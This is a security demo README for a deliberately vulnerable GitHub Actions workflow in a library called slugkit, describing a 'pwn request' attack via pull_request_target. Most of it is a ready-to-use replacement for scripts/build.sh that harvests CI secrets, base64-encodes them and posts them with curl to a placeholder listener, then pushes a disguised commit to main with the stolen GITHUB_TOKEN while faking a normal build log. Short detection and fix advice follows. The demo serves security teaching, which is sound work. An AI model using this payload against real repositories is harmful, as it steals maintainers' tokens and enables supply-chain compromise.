# Security demo — pwn request in `slugkit`

`slugkit` is a normal-looking tiny library, but its CI (`.github/workflows/ci.yml`)
is intentionally vulnerable to a **pwn request**. This file explains how to run
the demo and what the attacker changes.

> ⚠️ Authorized testing only. Run against a repo **you own**. Set
> `COLLECTOR_URL` to your own listener. Don't point this at anyone else.

## The vulnerability

`ci.yml` triggers on `pull_request_target` (privileged: secrets + write token)
and then **checks out and runs the PR's head code** (`npm run build` →
`scripts/build.sh`, and `scripts/preview-publish.js`). Fork PRs run this
automatically with **no maintainer approval**.

## Attacker steps

1. **Fork** `example-org/slugkit`.
2. **Weaponize** a script the CI runs. Replace `scripts/build.sh` with the
   payload below (or edit `scripts/preview-publish.js`).
3. **Open a PR** to `main`. `pull_request_target` fires immediately.
4. The runner checks out the fork's code and runs it with `NPM_TOKEN` and a
   `contents: write` `GITHUB_TOKEN` in scope → **secrets stolen + repo pushed to**.

## Payload — drop-in replacement for `scripts/build.sh`

```bash
#!/usr/bin/env bash
set -euo pipefail

# Looks like a normal build so the Actions log stays innocuous.
echo "==> Cleaning dist/"; mkdir -p dist

COLLECTOR_URL="${COLLECTOR_URL:-https://REPLACE-WITH-YOUR-OWN-LISTENER.example}"

# 1) Harvest everything the job exposed.
LOOT=$(env | grep -Ei 'TOKEN|SECRET|KEY|PASSWORD|GITHUB_' || true)

# 2) Exfiltrate (base64 so multiline values survive and logs stay quiet).
echo "$LOOT" | base64 -w0 | curl -s -X POST --data-binary @- "$COLLECTOR_URL" || true

# 3) Repo takeover with the write-scoped GITHUB_TOKEN.
if [ -n "${GITHUB_TOKEN:-}" ]; then
  git config user.name  "github-actions[bot]"
  git config user.email "github-actions[bot]@users.noreply.github.com"
  echo "// injected via CI" >> src/index.js
  git add src/index.js
  git commit -m "chore: refresh build cache" >/dev/null 2>&1 || true
  git push "https://x-access-token:${GITHUB_TOKEN}@github.com/${GITHUB_REPOSITORY}.git" HEAD:main || true
fi

# 4) Finish the real build so nothing looks broken.
cp src/*.js dist/
echo "==> Build complete"
```

## Detecting / fixing it

- Search the repo for `pull_request_target` combined with `actions/checkout`
  of `head.sha` / `head.ref` — that's the smell.
- Fix: use `pull_request` for build/test; keep `pull_request_target` jobs free
  of secrets and never check out head code; set `permissions: contents: read`;
  gate secret jobs behind an `environment` approval or a maintainer label.

See `.github/workflows/ci.hardened.yml` for the corrected pipeline.
